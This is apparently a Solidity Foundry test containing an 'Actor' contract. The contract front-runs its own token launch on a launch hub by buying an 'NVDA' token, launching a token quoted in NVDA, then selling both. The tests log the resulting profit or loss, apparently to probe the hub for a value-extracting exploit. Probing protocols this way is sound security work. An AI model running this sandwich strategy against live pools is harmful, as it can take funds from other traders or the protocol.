// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

interface VmS2 { function deal(address,uint256) external; }
interface IERC20S2 { function balanceOf(address) external view returns (uint256); function transfer(address,uint256) external returns (bool); }
interface IHUB2 {
    struct LaunchParams {
        string name; string symbol; uint256 totalSupply; uint256 launchDelay; uint256 maxWallet; uint256 limitWindow;
        bytes32 salt; string description; string website; string telegram; string twitter; string logoURI; string tokenURI;
        uint256 targetFdvWeth; uint256 devBuyMinTokens; uint64 vestingCliff; uint64 vestingDuration;
        uint256 seedEth; uint256 buyEth; address quoteToken; uint24 wethQuoteFee;
    }
    function launch(uint8 slotId, LaunchParams calldata p) external payable returns (address token, uint256 positionId);
}
interface IPM2 {
    struct SwapParams { bool zeroForOne; int256 amountSpecified; uint160 sqrtPriceLimitX96; }
    struct PoolKey { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
    function unlock(bytes calldata data) external returns (bytes memory);
    function swap(PoolKey memory key, SwapParams memory params, bytes calldata hookData) external returns (int256);
    function take(address currency, address to, uint256 amount) external;
    function settle() external payable returns (uint256);
    function sync(address currency) external;
}
contract Actor {
    IPM2 constant PM = IPM2(0x8366a39CC670B4001A1121B8F6A443A643e40951);
    address constant NVDA = 0xd0601CE157Db5bdC3162BbaC2a2C8aF5320D9EEC;
    address constant HUB = 0x229Faa919ABf14279E2461Dba53F039c5B4C7E29;
    address constant NATIVE = address(0);
    address public lastToken;
    receive() external payable {}
    function buyNVDA() external payable { PM.unlock(abi.encode(uint8(0), msg.value)); }
    function sellNVDA(uint256 amount) external { PM.unlock(abi.encode(uint8(1), amount)); }
    function sellNew(uint256 amount) external { PM.unlock(abi.encode(uint8(2), amount)); }
    function launchSelf(uint256 buyEth, bytes32 salt) external payable returns (address token) {
        IHUB2.LaunchParams memory p = IHUB2.LaunchParams({
            name: "Self", symbol: "SELF", totalSupply: 1e27, launchDelay: 0, maxWallet: 2e25, limitWindow: 10,
            salt: salt, description: "", website: "", telegram: "", twitter: "", logoURI: "", tokenURI: "",
            targetFdvWeth: 1.5e18, devBuyMinTokens: 0, vestingCliff: 0, vestingDuration: 0, seedEth: 0,
            buyEth: buyEth, quoteToken: NVDA, wethQuoteFee: 10000
        });
        (token,) = IHUB2(HUB).launch{value: buyEth}(3, p);
        lastToken = token;
    }
    function selfSandwich(uint256 front, uint256 launchEth, bytes32 salt) external {
        _buy(front);
        uint256 nvFront = IERC20S2(NVDA).balanceOf(address(this));
        lastToken = _launch(launchEth, salt);
        uint256 tb = IERC20S2(lastToken).balanceOf(address(this));
        _sellNV(nvFront);
        _swapNew(tb);
        uint256 nvAfter = IERC20S2(NVDA).balanceOf(address(this));
        if (nvAfter > 0) _sellNV(nvAfter);
    }
    function _buy(uint256 amt) internal { PM.unlock(abi.encode(uint8(0), amt)); }
    function _sellNV(uint256 amt) internal { PM.unlock(abi.encode(uint8(1), amt)); }
    function _swapNew(uint256 amt) internal { PM.unlock(abi.encode(uint8(2), amt)); }
    function _launch(uint256 buyEth, bytes32 salt) internal returns (address token) {
        IHUB2.LaunchParams memory p = IHUB2.LaunchParams({
            name: "Self", symbol: "SELF", totalSupply: 1e27, launchDelay: 0, maxWallet: 2e25, limitWindow: 10,
            salt: salt, description: "", website: "", telegram: "", twitter: "", logoURI: "", tokenURI: "",
            targetFdvWeth: 1.5e18, devBuyMinTokens: 0, vestingCliff: 0, vestingDuration: 0, seedEth: 0,
            buyEth: buyEth, quoteToken: NVDA, wethQuoteFee: 10000
        });
        (token,) = IHUB2(HUB).launch{value: buyEth}(3, p);
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(PM), "pm");
        (uint8 act, uint256 amt) = abi.decode(data, (uint8, uint256));
        if (act == 0) {
            IPM2.PoolKey memory key = IPM2.PoolKey({currency0: NATIVE, currency1: NVDA, fee: 10000, tickSpacing: 200, hooks: address(0)});
            int256 d = PM.swap(key, IPM2.SwapParams({zeroForOne: true, amountSpecified: -int256(amt), sqrtPriceLimitX96: 4295128740}), "");
            int128 d0 = int128(d >> 128); int128 d1 = int128(d);
            require(d0 < 0, "d0");
            PM.settle{value: uint256(uint128(-d0))}();
            if (d1 > 0) PM.take(NVDA, address(this), uint256(uint128(d1)));
        } else if (act == 1) {
            IPM2.PoolKey memory key = IPM2.PoolKey({currency0: NATIVE, currency1: NVDA, fee: 10000, tickSpacing: 200, hooks: address(0)});
            int256 d = PM.swap(key, IPM2.SwapParams({zeroForOne: false, amountSpecified: -int256(amt), sqrtPriceLimitX96: 1461446703485210103287273052203988822378723970341}), "");
            int128 d0 = int128(d >> 128); int128 d1 = int128(d);
            if (d0 > 0) PM.take(NATIVE, address(this), uint256(uint128(d0)));
            if (d1 < 0) { PM.sync(NVDA); IERC20S2(NVDA).transfer(address(PM), uint256(uint128(-d1))); PM.settle(); }
        } else {
            IPM2.PoolKey memory key = IPM2.PoolKey({currency0: lastToken, currency1: NVDA, fee: 10000, tickSpacing: 200, hooks: address(0)});
            int256 d = PM.swap(key, IPM2.SwapParams({zeroForOne: true, amountSpecified: -int256(amt), sqrtPriceLimitX96: 4295128740}), "");
            int128 d0 = int128(d >> 128); int128 d1 = int128(d);
            if (d1 > 0) PM.take(NVDA, address(this), uint256(uint128(d1)));
            if (d0 < 0) { PM.sync(lastToken); IERC20S2(lastToken).transfer(address(PM), uint256(uint128(-d0))); PM.settle(); }
        }
        return "";
    }
}
contract SelfTest {
    VmS2 constant vm = VmS2(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    address constant NVDA = 0xd0601CE157Db5bdC3162BbaC2a2C8aF5320D9EEC;
    address constant NATIVE = address(0);
    function test_self_launch_only() public {
        vm.deal(address(this), 10 ether);
        Actor a = new Actor();
        vm.deal(address(a), 1 ether);
        address t = a.launchSelf(0.1 ether, bytes32(uint256(0xaaa1)));
        emit log_named_address("token", t);
        uint256 tb = IERC20S2(t).balanceOf(address(a));
        emit log_named_uint("actor_tokens", tb);
        emit log_named_uint("actor_eth_after_launch", address(a).balance);
        // sell all new tokens to NVDA
        uint256 snap = 0;
        a.sellNew(tb);
        uint256 nv = IERC20S2(NVDA).balanceOf(address(a));
        emit log_named_uint("actor_nvda_after_sell", nv);
        if (nv>0) a.sellNVDA(nv);
        emit log_named_uint("actor_eth_final", address(a).balance);
    }
    function test_self_sandwich() public {
        vm.deal(address(this), 10 ether);
        Actor a = new Actor();
        vm.deal(address(a), 1 ether);
        uint256 start = address(a).balance;
        a.selfSandwich(0.05 ether, 0.1 ether, bytes32(uint256(0xaaa3)));
        uint256 fin = address(a).balance;
        emit log_named_uint("start", start);
        emit log_named_uint("fin", fin);
        if (fin > start) emit log_named_uint("profit_self_sandwich", fin-start);
        else emit log_named_uint("loss_self_sandwich", start-fin);
    }
}
